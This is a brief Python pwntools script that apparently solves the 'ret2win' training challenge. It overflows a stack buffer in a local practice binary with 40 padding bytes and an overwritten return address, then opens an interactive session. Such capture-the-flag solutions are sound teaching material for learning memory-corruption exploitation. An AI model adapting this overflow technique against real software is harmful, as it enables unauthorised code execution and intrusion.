from pwn import *

r = process("./ret2win", stdin=process.PTY, stdout=process.PTY)

payload = b"a"*40
payload += p64(0x400756)

r.sendlineafter(b"> ", payload)
r.interactive()